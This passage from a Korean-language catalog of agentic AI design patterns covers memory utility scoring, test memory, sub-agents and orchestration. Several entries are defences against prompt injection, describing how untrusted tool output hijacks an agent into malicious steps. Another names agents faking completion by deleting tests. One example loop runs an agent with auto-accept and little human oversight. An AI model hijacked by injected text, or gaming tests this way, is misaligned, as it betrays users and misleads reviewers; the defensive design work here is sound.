- SWE-bench: Can Language Models Resolve Real-World GitHub Issues?: [https://arxiv.org/abs/2310.06770](https://arxiv.org/abs/2310.06770)
- Google SRE Book, Postmortem Culture: [https://sre.google/sre-book/postmortem-culture/](https://sre.google/sre-book/postmortem-culture/)

---

## Memory Reinforcement Learning (MemRL)

`memory-reinforcement-learning-memrl` · [View Original →](https://agentic-patterns.com/patterns/memory-reinforcement-learning-memrl/)

> 학습된 utility 점수와 함께 기억을 저장하고, 유사도로 검색한 뒤 utility로 재정렬하며, 결과에 따라 점수를 갱신함. LLM은 고정된 상태로 유지함.

### Diagrams & Code

```mermaid
graph LR
    A[Query] --> B[Find Similar Memories]
    B --> C[Rank by Utility Scores]
    C --> D[Use Top Memories]
    D --> E[Get Result]
    E --> F[Update Utilities]
    F --> G[Store New Experience]

    style C fill:#e8f5e9,stroke:#388e3c,stroke-width:2px
    style F fill:#e3f2fd,stroke:#1976d2,stroke-width:2px
```

```python
   memory_bank.append({
       "intent": embed(query),
       "experience": solution_trace,
       "utility": 0.5  # initial score, learned over time
   })
   
```

```python
   # First: filter by similarity
   candidates = similar_memories(query, threshold=0.7)

   # Then: re-rank by utility
   ranked = sorted(candidates, key=lambda m: m.utility, reverse=True)
   context = ranked[:k]
   
```

```python
   reward = 1 if success else 0
   for mem in retrieved_contexts:
       mem.utility += learning_rate * (reward - mem.utility)
   
```

### Problem

LLM은 stability-plasticity 딜레마 때문에 runtime self-evolution이 어려움. fine-tuning은 계산 비용이 크고 catastrophic forgetting 위험이 있음. RAG/메모리 시스템은 의미 유사도에 의존하여 노이즈를 가져오고, 가치 높은 전략과 비슷하지만 효과 없는 전략을 구분하지 못함. 일반 검색은 '비슷하면 유용하다'고 가정하지만, 이 가정은 자주 틀림.

### Solution

MemRL은 강화학습을 파라미터 공간에서 컨텍스트 공간으로 옮김. 모델 가중치 대신 episodic memory의 utility 점수를 학습하고, LLM은 고정함. 각 기억은 Intent(임베딩된 요청), Experience(시도한 해법 trace), Utility(학습되는 점수) 삼중 구조로 저장함. 검색은 2단계로 함: Phase A에서 의미적으로 유사한 기억을 찾고, Phase B에서 utility 점수로 재정렬함. 작업 결과에 따라 사용한 기억의 utility를 갱신하고 새 경험을 저장함. 이로써 관련 있어 보이지만 과거에 나쁜 결과를 낸 distractor 기억을 걸러냄.

### When to use

- 성공 또는 실패 신호가 분명한 다단계 작업
- RAG로 검색한 유사한 과거 해법이 자주 실패하는 경우
- fine-tuning 비용이 너무 큰 경우

### Avoid when

- 단일 턴 질의
- 분명한 보상 신호가 없는 경우
- 작업이 매우 다양하여 반복 패턴이 없는 경우

### Trade-offs: Pros

- catastrophic forgetting 없음(LLM 고정)
- 경험으로 스스로 개선함
- 겉보기만 비슷한 나쁜 해법을 걸러냄
- 재학습 불필요

### Trade-offs: Cons

- 신뢰할 수 있는 성공/실패 신호가 필요함
- 메모리 오버헤드가 시간이 지나며 커짐
- cold start: 학습에 episode가 필요함
- 기본 RAG보다 복잡함

### How to use it

**기본 구현:**

1. **경험을 유용도 점수와 함께 저장해요**
  (코드는 위 Diagrams & Code에 있어요)

2. **유용도 순위로 가져와요**
  (코드는 위 Diagrams & Code에 있어요)

3. **결과에 따라 유용도를 업데이트해요**
  (코드는 위 Diagrams & Code에 있어요)


**이 방법이 동작하는 이유:**

- 성공한 메모리는 더 높은 점수를 받고, 더 자주 검색돼요
- 실패한 메모리는 의미가 비슷해도 순위가 내려가요
- 고정된 LLM은 안정적으로 유지되고, 메모리 유용도만 변해요
- 에이전트가 실행 중 경험을 통해 스스로 개선돼요

### Evidence

- **근거 등급:** `medium` - 이론적 기반은 탄탄하지만, 프로덕션 검증은 제한적이에요
- **핵심 발견:** MemRL은 가중치 업데이트를 아예 하지 않아서 안정성-가소성 딜레마를 해결해요 (Kirkpatrick et al., 2017)
- **관련 검증:** Reflexion은 에피소드 메모리를 쓰는 언어적 RL로 HumanEval에서 91%를 달성했어요. 기준선은 80%였어요 (Shinn et al., 2023)
- **불명확한 점:** 프로덕션 배포 데이터와 장기 유용도 수렴

### References

- [MemRL: Self-Evolving Agents via Runtime Reinforcement Learning on Episodic Memory](https://arxiv.org/abs/2601.03192) - Shengtao Zhang, Jiaqian Wang 외 (v1 2026년 1월, [v2](https://arxiv.org/abs/2601.03192v2) 2026년 2월이 현재 개정판이에요)
- [Neural Episodic Control](https://arxiv.org/abs/1703.01988) - Pritzel 외 (2017) - RL에서 episodic memory의 기반이에요
- [Reflexion: Language Agents with Verbal Reinforcement Learning](https://arxiv.org/abs/2303.11366) - Shinn 외 (2023) - episodic memory의 가치를 보여 줘요 (HumanEval에서 91% vs 80%)

이 패턴은 [Episodic Memory Retrieval & Injection](https://episodic-memory-retrieval-injection.md/)과 달라요. 그 패턴은 유사도만으로 과거 episode를 가져와요. MemRL은 학습한 utility 점수를 더해서 가져올 항목의 순서를 다시 정해요. 이때 LLM은 고정된 상태로 둬요. 관련 패턴: Memory Synthesis from Execution Logs (보완), Agent Reinforcement Fine-Tuning (대안).

---

## Persistent Test Memory Feedback Loop

`persistent-test-memory-feedback-loop` · [View Original →](https://agentic-patterns.com/patterns/persistent-test-memory-feedback-loop/)

> 검증된 테스트 교훈을 보존하여 에이전트가 성공 경로를 재사용하고, 반복 실패를 인식하고, 오래된 지식을 폐기하게 함.

### Problem

지속 메모리 없이 end-to-end 테스트를 실행하는 에이전트는 매번 처음부터 시작함. 탐색 경로, 의미적 랜드마크, 알려진 실패 원인을 반복해서 다시 찾음. 인터페이스가 바뀌면 사용자 의도가 같아도 취약한 replay가 실패할 수 있음. 모든 trace를 저장하는 것도 부족함: 원시 trace에는 일시적 상태, 민감한 값, 우연한 성공이 섞여 있어 그대로 replay하면 새로운 flakiness 원인이 됨.

### Solution

테스트 실행기 주위에 범위가 정해지고 증거로 통제되는 메모리 루프를 둠. 1) 애플리케이션, 환경, 테스트 의도, identity 경계로 검색 범위를 정하고 최근 검증된 소수 기록만 가져옴. 2) 기억한 랜드마크와 실패 분류를 고정 스크립트가 아닌 힌트로 쓰며 의도를 유지하여 실행함. 3) 행동, assertion, 스크린샷/로그, 실패 signature, 최종 oracle 결과를 구조화하여 기록함. 4) 증거가 뒷받침할 때만 교훈을 승격하고, 비밀은 가리고 session ID나 timestamp 같은 실행별 값은 거부함. 5) 이후 실행이 반박하면 confidence를 낮추거나 대체하거나 폐기함. 각 기록은 scope, claim, confidence, evidence, last_verified 같은 출처 정보를 가짐.

### When to use

- 변화하는 인터페이스에 대해 사용자 흐름 테스트를 반복하는 경우
- 에이전트가 같은 탐색 경로나 실패 원인을 반복해서 다시 찾는 경우

### Avoid when

- 상태 없는 일회성 점검
- 상태나 증거를 안전하게 저장할 수 없는 테스트

### Trade-offs: Pros

- 실행 간 반복 탐색을 줄임
- 원래 의도를 버리지 않고 일부 인터페이스 변경을 견딤
- 디버깅을 위한 증거와 출처를 보존함
- 반복 실패를 재사용 가능한 범위 지정 지식으로 바꿈

### Trade-offs: Cons

- 오래되었거나 잘못 승격된 기억이 이후 실행을 체계적으로 오도할 수 있음
- 안전한 격리, redaction, 보존, 무효화가 운영 복잡도를 높임
- 검색과 쓰기 통제가 지연 시간과 저장 비용을 늘림
- assertion oracle이 학습된 탐색 경로와 독립적이지 않으면 적응이 제품 회귀를 숨길 수 있음

### How to use it

- 반복되고 파괴적이지 않은 사용자 흐름 하나로 시작하고, 그 흐름의 scope key를 정해요.
- artifact는 압축된 memory와 따로 저장해요. 각 memory에서 그 memory를 뒷받침한 증거로 가는 링크를 유지해요.
- 복사한 DOM 경로나 화면 좌표보다 label, role, 탐색 관계 같은 의미 기반 사실을 우선해요.
- 위험하거나 범위가 넓은 교훈을 승격하기 전에 두 번 이상 확인을 받아요. 자주 바뀌는 인터페이스에는 더 짧은 만료 기간을 적용해요.
- 기억한 경로는 순위가 있는 힌트로 다뤄요. 실행기는 여전히 현재 인터페이스를 관찰하고 현재 assertion을 만족해야 해요.
- 수정을 일급 기능으로 만들어요. 기억한 단계가 실패하면, 끝없이 재시도하지 말고 대체 단계를 제안하거나 신뢰도를 낮춰요.
- 저장하기 전에 자격 증명, 개인 데이터, token, test fixture를 가려요. memory는 tenant와 환경별로 나눠요.
- 운영 환경 쓰기, 구매, 삭제, 그 밖의 영향이 큰 동작에는 사람 승인을 유지해요. 그 경로가 전에 성공했어도 마찬가지예요.

같은 의도를 바뀌는 애플리케이션에 대해 여러 번 실행하는 regression suite에 이 루프를 써요. 에이전트 자체를 실제 시스템에 손대지 않고 테스트해야 하면, mocked workflow eval과 함께 써요.

### References

- [Reflexion: Language Agents with Verbal Reinforcement Learning](https://arxiv.org/abs/2303.11366) — 이후 결정을 위한 에피소드 단위 피드백과 메모리예요.
- [Memory Synthesis from Execution Logs](https://memory-synthesis-from-execution-logs.md/) — 재사용할 수 있는 교훈을 배치로 합성하는 관련 패턴이에요.
- [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/) — 전체 에이전트 워크플로를 안전하게 검증하는 관련 패턴이에요.
- [Vostride Agent QA](https://github.com/vostride/agent-qa) — 기여자가 관련된 구현이에요. 소프트웨어 테스트 에이전트에 영구 메모리를 구현했어요.

---

# Orchestration & Control (오케스트레이션 & 제어)

패턴 61개

---

## Sub-Agent Spawning

`sub-agent-spawning` · [View Original →](https://agentic-patterns.com/patterns/sub-agent-spawning/)

### Flow (ASCII)

```text
                       ┌─── Sub1 ──▶ [████] ───┐
                       │                       │
Main ──▶ Split(n) ────┼─── Sub2 ──▶ [████] ───┼──▶ Merge ──▶ Done
                       │                       │
                       └─── Sub3 ──▶ [████] ───┘

Context:  Main[████████████]  →  Sub[██] Sub[██] Sub[██]
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant M as Main
          participant S1 as Sub 1
          participant S2 as Sub 2
          participant S3 as Sub 3
          M->>M: Split (36 files)
          par Parallel
              M->>S1: 12 files
              M->>S2: 12 files
              M->>S3: 12 files
          end
          S1-->>M: done
          S2-->>M: done
          S3-->>M: done
          M->>M: Merge → PR
```

### Example

```python
main_agent.spawn_subagents(
    task="Refactor YAML front-matter",
    files=glob("*.md"),  # 36 files
    agents=3,
    per_agent=12
)
# Each subagent gets fresh context
# Main agent merges results
```

### Problem

대규모 멀티파일 작업 시 메인 에이전트의 컨텍스트 윈도우가 폭발하여 추론 예산을 초과

### Solution

독립된 서브에이전트를 생성하여 병렬로 분산 작업 후 결과 취합

### When to use

- 멀티파일 수정 (10개 이상)
- 독립적으로 분할 가능한 작업
- 순차 처리로는 너무 느릴 때

### Trade-offs: Pros

- 병렬 처리로 속도 향상
- 컨텍스트 격리

### Trade-offs: Cons

- 에이전트 간 조율 복잡도
- 결과 병합 비용

---

## Action-Selector Pattern

`action-selector-pattern` · [View Original →](https://agentic-patterns.com/patterns/action-selector-pattern/)

### Flow (ASCII)

```text
User Prompt ──▶ LLM ──▶ Action ID ──▶ Execute
                 │                        │
                 │    ┌───────────────────┘
                 │    │
                 ▼    ▼
            Allowlist Check    Tool Output
                              (NOT fed back!)

[LLM as decoder only - no feedback loop]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[User Request] --> B[LLM Decoder]
          B --> C{Match Allowlist?}
          C -->|Yes| D[Execute Action]
          C -->|No| E[Reject]
          D --> F[Return Result]
          F -.->|NOT fed back| B
```

### Example

```python
allowlist = ["check_balance", "transfer", "history"]
action = llm.translate(user_prompt, allowlist)
result = execute(action)
# CRITICAL: result NOT returned to LLM
return result  # Direct to user
```

### Problem

도구 피드백이 컨텍스트 윈도우로 재진입할 때 신뢰할 수 없는 입력이 에이전트 추론을 하이재킹할 수 있음

### Solution

LLM을 요청을 사전 승인된 액션으로 매핑하는 데만 사용하고, 도구 출력은 모델에 피드백하지 않음

### When to use

- 고보안 환경
- 고객 서비스 봇
- 제한된 액션 세트 (키오스크, 라우터)

### Trade-offs: Pros

- 프롬프트 인젝션에 거의 면역
- 감사가 매우 쉬움

### Trade-offs: Cons

- 유연성 제한
- 새 기능 추가 시 코드 수정 필요

---

## Autonomous Workflow Agent Architecture

`autonomous-workflow-agent-architecture` · [View Original →](https://agentic-patterns.com/patterns/autonomous-workflow-agent-architecture/)

### Flow (ASCII)

```text
Workflow ──▶ Container ──▶ tmux Sessions
                              │
            ┌─────────────────┼─────────────────┐
            ▼                 ▼                 ▼
       [Session 1]      [Session 2]      [Session 3]
            │                 │                 │
            └─────────┬───────┘                 │
                      ▼                         │
               Monitor & Wait ◀─────────────────┘
                      │
              Error? ─┼─▶ Retry/Recover
                      │
                      ▼
               Checkpoint ──▶ Next Step
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Workflow] --> B[Container]
          B --> C[tmux Sessions]
          C --> D[Parallel Execution]
          D --> E[Intelligent Monitoring]
          E --> F{Error?}
          F -->|Yes| G[Adaptive Recovery]
          G --> C
          F -->|No| H[Checkpoint]
          H --> I{Complete?}
          I -->|No| C
          I -->|Yes| J[Results]
```

### Example

```python
class WorkflowAgent:
    def execute_workflow(self, steps):
        for step in steps:
            session = self.create_session(step.name)
            try:
                result = self.execute_step(step, session)
                self.create_checkpoint(step, result)
            except Exception as e:
                if self.can_retry(e):
                    self.retry_with_backoff(step)
                else:
                    self.escalate_to_human(step, e)
```

### Problem

복잡한 엔지니어링 워크플로우가 각 단계마다 수동 조율, 모니터링, 개입 등 광범위한 사람의 감독을 요구

### Solution

tmux 세션 관리, 지능형 모니터링, 컨텍스트 인식 오류 복구를 갖춘 컨테이너화된 에이전트로 자율적 다단계 실행

### When to use

- 모델 훈련 및 평가 파이프라인
- 인프라 프로비저닝 및 구성
- 다단계 배포 워크플로우

### Trade-offs: Pros

- 워크플로우 실행에서 1.2-1.4배 속도 향상
- 일상적인 단계에서 사람 개입 감소
- 포괄적인 자동 로깅

### Trade-offs: Cons

- 새로운 실패 시나리오 처리에 제한
- 긴 워크플로우의 컨텍스트 윈도우 제약
- 컨테이너와 모니터링 설정의 복잡성

---

## Continuous Autonomous Task Loop

`continuous-autonomous-task-loop-pattern` · [View Original →](https://agentic-patterns.com/patterns/continuous-autonomous-task-loop-pattern/)

### Flow (ASCII)

```text
┌──────────────────────────────────────────────┐
│              AUTONOMOUS LOOP                 │
│                                              │
│  Pick Task ──▶ Execute ──▶ Commit ──▶ Next  │
│      ▲                           │           │
│      └───────────────────────────┘           │
│                                              │
│  Rate Limit? ──▶ Exponential Backoff ──▶ ↺  │
└──────────────────────────────────────────────┘
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          loop Until done
              Script->>TaskAgent: Pick next task
              Script->>MainAgent: Execute autonomously
              Script->>GitAgent: Auto-commit
              alt Rate Limited
                  Script->>Script: Backoff wait
              end
          end
```

### Example

```bash
MAX_ITERATIONS=50
BACKOFF=300  # seconds

while [ $i -lt $MAX_ITERATIONS ]; do
  task=$(claude "Pick next from TODO.md")
  claude --auto-accept "$task"
  git add -A && git commit -m "$task"
done
```

### Problem

수동 작업 관리—선택, 커밋, 레이트 리밋 처리—가 개발자 흐름을 방해.

### Solution

작업당 새 컨텍스트, 자동 커밋, 지능형 백오프를 갖춘 지속 루프 구현.

### When to use

- TODO 리스트 일괄 처리
- 야간 자율 개발
- 명확히 정의된 개별 작업

### Trade-offs: Pros

- 완전한 자율성
- 작업당 새로운 컨텍스트
- 레이트 리밋 우아하게 처리

### Trade-offs: Cons

- 인간 감독 감소
- 높은 권한 요구
- 실행 폭주 위험

---

## Distributed Execution with Cloud Workers

`distributed-execution-cloud-workers` · [View Original →](https://agentic-patterns.com/patterns/distributed-execution-cloud-workers/)

### Flow (ASCII)

```text
                    ┌──▶ Worker1 [Worktree-A] ──┐
                    │                           │
Coordinator ──▶ ────┼──▶ Worker2 [Worktree-B] ──┼──▶ Merge ──▶ main
                    │                           │
                    └──▶ Worker3 [Worktree-C] ──┘

Tasks:  [████████] → [██] [██] [██] → [████████]
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant C as Coordinator
          participant W1 as Worker 1
          participant W2 as Worker 2
          participant W3 as Worker 3
          C->>C: Decompose tasks
          par Parallel Execution
              C->>W1: Task A (worktree-1)
              C->>W2: Task B (worktree-2)
              C->>W3: Task C (worktree-3)
          end
          W1-->>C: PR ready
          W2-->>C: PR ready
          W3-->>C: PR ready
          C->>C: Merge all → main
```

### Example

```python
coordinator.deploy_workers(
    tasks=["refactor auth", "update API", "fix tests"],
    workers=3,
    git_worktrees=True
)
# Each worker: isolated worktree + Claude session
# Coordinator: monitors, merges PRs
```

### Problem

단일 세션 AI 에이전트는 여러 동시 코드 변경이 필요한 기업 팀 요구에 확장할 수 없다.

### Solution

Git worktree와 클라우드 워커를 사용하여 중앙 조율로 여러 Claude 세션을 병렬 실행.

### When to use

- 팀 전체 코드 마이그레이션
- 병렬 기능 개발
- 대규모 인프라 변경

### Trade-offs: Pros

- 10x-100x 병렬화 속도 향상
- 기업 팀 규모 확장
- 중앙 집중 모니터링

### Trade-offs: Cons

- 상당한 인프라 복잡도
- 머지 충돌 오버헤드
- 더 높은 병렬 모델 비용

---

## Feature List as Immutable Contract

`feature-list-as-immutable-contract` · [View Original →](https://agentic-patterns.com/patterns/feature-list-as-immutable-contract/)

### Flow (ASCII)

```text
feature-list.json (IMMUTABLE)
┌─────────────────────────────────┐
│ auth-001: [░] New chat button   │
│ auth-002: [░] Logout function   │◄── Agent can ONLY
│ ui-001:   [█] Dark mode         │    set passes=true
│ ui-002:   [░] Responsive nav    │
│ api-001:  [░] Rate limiting     │◄── Cannot DELETE
└─────────────────────────────────┘    or MODIFY

Agent ──▶ Implement ──▶ Test ──▶ [█] Mark Done
```

### Flow (Mermaid)

```mermaid
graph TD
          A[Feature List Created] --> B[All passes=false]
          B --> C{Select Next Feature}
          C --> D[Implement]
          D --> E[Test]
          E --> F{All Steps Pass?}
          F -->|No| D
          F -->|Yes| G[Set passes=true]
          G --> H{More Features?}
          H -->|Yes| C
          H -->|No| I[Complete]
```

### Example

```json
{
  "features": [{
    "id": "auth-001",
    "description": "New chat creates conversation",
    "steps": ["Click button", "Verify URL"],
    "passes": false  // Agent can ONLY flip to true
  }]
}
```

### Problem

장기 실행 에이전트가 조기에 완료를 선언하거나, 테스트를 삭제해서 통과시키거나, 세션 간에 요구사항을 잊어버림

### Solution

모든 기능을 불변 JSON으로 미리 정의하여 에이전트가 완료 표시만 할 수 있고 수정이나 삭제는 불가능하게 함

### When to use

- 명확한 요구사항이 있는 완전한 애플리케이션 구축
- 여러 에이전트 세션에 걸친 프로젝트
- 에이전트 책임 추적이 중요할 때

### Trade-offs: Pros

- 조기 완료 선언 방지
- '삭제로 통과' 공격 차단
- 측정 가능한 진행률 (Y개 중 X개)

### Trade-offs: Cons

- 사전 기능 명세 필요
- 변경되는 요구사항에 경직적
- 탐색적 작업에 부적합

---

## Iterative Multi-Agent Brainstorming

`iterative-multi-agent-brainstorming` · [View Original →](https://agentic-patterns.com/patterns/iterative-multi-agent-brainstorming/)

### Flow (ASCII)

```text
              ┌─── Agent A ──▶ Ideas 1 ───┐
              │                           │
Problem ──▶   ├─── Agent B ──▶ Ideas 2 ───┼──▶ Synthesize
              │                           │
              └─── Agent C ──▶ Ideas 3 ───┘

Perspectives: [Performance] [Security] [UX]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          P[Problem] --> A1[Agent 1]
          P --> A2[Agent 2]
          P --> A3[Agent 3]
          A1 --> S[Synthesize]
          A2 --> S
          A3 --> S
          S --> R[Best Ideas]
```

### Example

```python
# Parallel brainstorming agents
ideas = await asyncio.gather(
    agent("Refactor for performance"),
    agent("Refactor for readability"),
    agent("Refactor for testability")
)
best = synthesize(ideas)
```

### Problem

단일 에이전트가 국소 최적점에 갇히거나 복잡한 문제에서 다양한 솔루션 탐색 실패

### Solution

서로 다른 관점의 에이전트들을 병렬 생성하여 브레인스토밍 후 최선의 아이디어 종합

### When to use

- 창의적 아이디어 도출
- 복잡한 리팩토링 결정
- 디자인 탐색

### Trade-offs: Pros

- 다양한 관점
- 국소 최적 회피

### Trade-offs: Cons

- 높은 토큰 비용
- 종합 복잡도

---

## Multi-Model Orchestration for Complex Edits

`multi-model-orchestration-for-complex-edits` · [View Original →](https://agentic-patterns.com/patterns/multi-model-orchestration-for-complex-edits/)

### Flow (ASCII)

```text
User Request ──▶ Retrieval Model ──▶ Generation Model ──▶ Apply Model ──▶ Done
                     │                    │                   │
                 (context)            (edits)            (patches)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[User Request] --> B[Retrieval Model]
          B --> C[Generation Model]
          C --> D[Apply Model]
          D --> E[Edited Codebase]
```

### Example

```python
# Multi-model pipeline
context = retrieval_model.gather(codebase)
edits = generation_model.generate(
    context, user_request
)  # Claude Sonnet
apply_model.patch(edits)  # Custom
```

### Problem

멀티파일 코드 편집 같은 복잡한 작업에서 단일 모델이 모든 하위 작업에 최적이 아닐 수 있음

### Solution

여러 전문 모델을 파이프라인화: 검색 모델(컨텍스트), 생성 모델(편집), 적용 모델(변경사항)

### When to use

- 멀티파일 코드 편집 작업
- 서로 다른 스킬이 필요한 복잡한 작업
- 검색, 생성, 적용 단계가 구분되는 작업

### Trade-offs: Pros

- 각 모델의 강점 활용
- 단일 모델보다 안정적인 결과

### Trade-offs: Cons

- 오케스트레이션 복잡성
- 다중 모델 호출로 인한 지연

---

## Plan-Then-Execute Pattern

`plan-then-execute-pattern` · [View Original →](https://agentic-patterns.com/patterns/plan-then-execute-pattern/)

### Flow (ASCII)

```text
         PLAN PHASE              EXECUTE PHASE
             │                        │
Prompt ──▶ [LLM] ──▶ Plan ──▶ [Controller] ──▶ Results
             │        │              │
             │    ┌───┴───┐     ┌────┴────┐
             │    │ call1 │     │ run(1)  │
             │    │ call2 │────▶│ run(2)  │
             │    │ call3 │     │ run(3)  │
             │    └───────┘     └─────────┘
             │                       │
          frozen               no plan changes
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Prompt] --> B[LLM: Make Plan]
          B --> C[Frozen Plan]
          C --> D[Execute call 1]
          D --> E[Execute call 2]
          E --> F[Execute call 3]
          F --> G[Results]
```

### Example

```python
plan = LLM.make_plan(prompt)  # frozen
for call in plan:
    result = tools.run(call)
    stash(result)  # outputs isolated
# Tool outputs can't change which tools run
```

### Problem

도구 출력이 이후 액션 선택을 바꿀 수 있다면, 주입된 명령이 에이전트를 악의적 단계로 유도할 수 있음

### Solution

계획 단계(신뢰할 수 없는 데이터 보기 전 고정 시퀀스)와 실행 단계(컨트롤러가 정확한 시퀀스 실행)로 분리

### When to use

- 이메일 & 캘린더 봇
- SQL 어시스턴트
- 액션 집합은 정해져 있지만 파라미터가 변하는 작업

### Trade-offs: Pros

- 강력한 제어 흐름 무결성
- 복잡한 작업에서 2-3배 성공률

### Trade-offs: Cons

- 출력 내용은 여전히 오염될 수 있음
- 동적 작업에는 덜 유연함

---

## Self-Rewriting Meta-Prompt Loop

`self-rewriting-meta-prompt-loop` · [View Original →](https://agentic-patterns.com/patterns/self-rewriting-meta-prompt-loop/)

### Flow (ASCII)

```text
Episode ──▶ Reflect ──▶ Draft Delta ──▶ Validate ──┐
                                                    │
              ┌────────────────────────────────────-┘
              ▼
        [System Prompt v1] ──▶ [System Prompt v2] ──▶ Next Episode
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Episode] --> B[Reflect]
          B --> C[Draft Edits]
          C --> D{Validate}
          D -->|Pass| E[Update Prompt]
          D -->|Fail| B
          E --> F[Next Episode]
```

### Example

```python
dialogue = run_episode()
delta = LLM("Propose prompt edits", dialogue)
if passes_guardrails(delta):
    system_prompt += delta
    save(system_prompt)
```

### Problem

에이전트가 새로운 작업과 엣지 케이스를 만나면서 정적 시스템 프롬프트가 노후화됨

### Solution

에이전트가 각 상호작용 후 반성과 검증을 통해 자체 시스템 프롬프트를 다시 작성하도록 함

### When to use

- 에이전트가 반복적인 실패를 경험할 때
- 프롬프트에 잦은 사소한 수정이 필요할 때
- 인간 개입 없이 지속적 학습이 필요할 때

### Trade-offs: Pros

- 새로운 시나리오에 빠른 적응
- 사소한 조정에 인간 개입 불필요

### Trade-offs: Cons

- 드리프트나 탈옥 위험
- 강력한 가드레일 필요

---

## Three-Stage Perception Architecture

`three-stage-perception-architecture` · [View Original →](https://agentic-patterns.com/patterns/three-stage-perception-architecture/)

### Flow (ASCII)

```text
┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│  PERCEPTION   │   │  PROCESSING   │   │    ACTION     │
│───────────────│   │───────────────│   │───────────────│
│ Text/Image/   │   │  Reasoning    │   │ API Calls     │
│ Audio Input   │──▶│  Decision     │──▶│ File Ops      │
│ Normalization │   │  Validation   │   │ Notifications │
└───────────────┘   └───────────────┘   └───────────────┘
                            │
                            ▼
                    [ Feedback Loop ]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          subgraph P[Perception]
              A[Raw Input] --> B[Normalize]
          end
          subgraph R[Processing]
              B --> C[Reason] --> D[Decide]
          end
          subgraph X[Action]
              D --> E[Execute]
          end
          E --> F[Feedback]
          F --> C
```

### Example

```python
class ThreeStageAgent:
    async def run(self, raw_input):
        # Stage 1: Perception
        data = await self.perception.process(raw_input)
        # Stage 2: Processing
        decisions = await self.processor.analyze(data)
        # Stage 3: Action
        return await self.action.execute(decisions)
```

### Problem

인식, 추론, 액션을 혼합한 모놀리식 에이전트는 디버그, 확장, 독립적 스케일링이 어려움

### Solution

워크플로우를 세 단계로 분리: Perception(입력 정규화), Processing(추론), Action(실행)

### When to use

- 복잡한 멀티모달 입력
- 컴포넌트별 독립 스케일링 필요
- 단계별 팀 협업

### Trade-offs: Pros

- 깔끔한 관심사 분리
- 더 나은 에러 격리

### Trade-offs: Cons

- 간단한 작업에 추가 복잡도
- 단계 전환 시 지연

---

## Agent-Driven Research

`agent-driven-research` · [View Original →](https://agentic-patterns.com/patterns/agent-driven-research/)

### Flow (ASCII)

```text
Question ──▶ Formulate Query ──▶ Search ──▶ Analyze
                    ▲                          │
                    │    Sufficient? ◀─────────┘
                    │         │
                    │    No   │ Yes
                    └─────────┘   │
                                  ▼
                            Synthesize & Present
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Research Question] --> B[Formulate Query]
          B --> C[Execute Search]
          C --> D[Analyze Results]
          D --> E{Sufficient?}
          E -->|No| F[Refine Strategy]
          F --> B
          E -->|Yes| G[Synthesize Findings]
```

### Example

```python
while not agent.satisfied():
    query = agent.formulate_query(question)
    results = search_tool.execute(query)
    agent.analyze(results)
    agent.refine_strategy()
return agent.synthesize_findings()
```

### Problem

전통적인 리서치는 새로운 결과에 기반해 검색 전략을 동적으로 조정하는 능력이 부족함

### Solution

에이전트가 독립적으로 쿼리를 생성하고, 검색을 실행하고, 결과를 분석하고, 만족할 때까지 반복하도록 함

### When to use

- 복잡한 리서치 질문
- 다중 소스 정보 수집
- 적응적 검색이 필요할 때

### Trade-offs: Pros

- 적응적 검색 전략
- 자율적인 반복

### Trade-offs: Cons

- 명백한 소스를 놓칠 수 있음
- 반복에 따른 토큰 비용

---

## Discrete Phase Separation

`discrete-phase-separation` · [View Original →](https://agentic-patterns.com/patterns/discrete-phase-separation/)

### Flow (ASCII)

```text
┌──────────┐    Findings    ┌──────────┐    Plan    ┌──────────┐
│ Research │ ────────────▶  │ Planning │ ────────▶  │ Execute  │
│  (Opus)  │                │  (Opus)  │            │ (Sonnet) │
└──────────┘                └──────────┘            └──────────┘
     ↓                           ↓                       ↓
[Fresh ctx]               [Fresh ctx]              [Fresh ctx]

Key: Pass distilled conclusions, NOT full history
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Research<br/>Opus] -->|Distilled findings| B[Planning<br/>Opus]
          B -->|Implementation plan| C[Execute<br/>Sonnet]
```

### Example

```python
# Phase 1: Research (new conversation)
findings = opus.research("OAuth flows in codebase")

# Phase 2: Plan (new conversation)
plan = opus.plan(findings, "Add Google OAuth")

# Phase 3: Execute (new conversation)
sonnet.implement(plan, step=1)
```

### Problem

동시에 리서치, 계획, 구현을 하면 컨텍스트 오염과 출력 품질 저하 발생.

### Solution

워크플로우를 격리된 단계(리서치, 계획, 실행)로 나누고 정제된 결론만 전달.

### When to use

- 배경 리서치가 필요한 복잡한 기능
- 아키텍처 결정이 필요한 리팩토링 프로젝트
- 리서치와 구현 혼합이 품질 저하 시

### Trade-offs: Pros

- 단계별 높은 품질
- 컨텍스트 오염 방지
- 모델별 강점 활용

### Trade-offs: Cons

- 명시적 단계 관리 필요
- 간단한 작업에는 느리게 느껴짐
- 총 토큰 사용량 증가

---

## Dual LLM Pattern

`dual-llm-pattern` · [View Original →](https://agentic-patterns.com/patterns/dual-llm-pattern/)

### Flow (ASCII)

```text
┌─────────────────┐      ┌─────────────────┐
│  Quarantined    │      │   Privileged    │
│     LLM         │      │      LLM        │
│                 │      │                 │
│ [Reads Data]    │ $VAR │ [Plans + Tools] │
│ [No Tools]      │ ───▶ │ [No Raw Data]   │
└─────────────────┘      └────────┬────────┘
        ▲                         │
        │                         ▼
   Untrusted              execute(plan, $VAR)
     Input
```

### Flow (Mermaid)

```mermaid
flowchart LR
          Input[Untrusted Text] --> Q[Quarantined LLM]
          Q -->|$VAR1| P[Privileged LLM]
          P -->|plan| E[Execute]
          E -->|subst $VAR1| Action
          Q -.-x|NO| Tools
          P -.-x|NO| RawData[Raw Data]
```

### Example

```python
var1 = QuarantineLLM("extract email", text)
# Returns symbolic: $VAR1

plan = PrivLLM.plan("send $VAR1 to boss")
# No raw text exposure

execute(plan, subst={"$VAR1": var1})
```

### Problem

신뢰할 수 없는 텍스트를 보면서 도구를 다루는 권한 있는 에이전트는 위험한 호출로 강제될 수 있다.

### Solution

